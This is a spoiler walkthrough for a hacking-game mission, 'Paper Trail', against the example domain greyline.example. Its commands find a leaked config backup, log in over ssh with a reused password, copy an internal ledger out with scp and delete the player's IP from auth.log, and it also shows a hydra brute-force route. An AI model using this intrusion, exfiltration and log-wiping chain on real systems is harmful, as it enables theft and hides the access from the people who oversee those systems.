# Walkthrough: Paper Trail

Spoilers. Contract: [02-paper-trail.yaml](02-paper-trail.yaml). Deadline: 48h.

`# pw:` marks the password to type when asked.

## Find a password

Public records name Tunde Okafor, whose email name is also a login name.
`robots.txt` points to `/old/`, where a settings backup holds a password.

```sh
whois greyline.example
dig greyline.example
curl http://greyline.example/robots.txt
curl http://greyline.example/old/
curl http://greyline.example/old/config.bak
```

## Take the ledger

Tunde reused that password for ssh.

```sh
ssh tokafor@greyline.example                        # pw: letmein2019
grep -r withheld /srv
cat /srv/accounts/archive/ledger-internal.csv
exit
scp tokafor@greyline.example:/srv/accounts/archive/ledger-internal.csv .    # pw: letmein2019
```

## Clear your logins

Do this last: `scp` is logged as a login too.

```sh
ssh tokafor@greyline.example                        # pw: letmein2019
sed -i '/198.51.100.99/d' /var/log/auth.log
exit
```

## The loud way

Instead of searching the website, guess the password with
`hydra -l tokafor -P /usr/share/wordlists/common.txt ssh://greyline.example`.
It still wins, but it adds 45 noise, enough to make the admins suspicious.
Add a fast `nmap -T4` scan and they are hunting you.
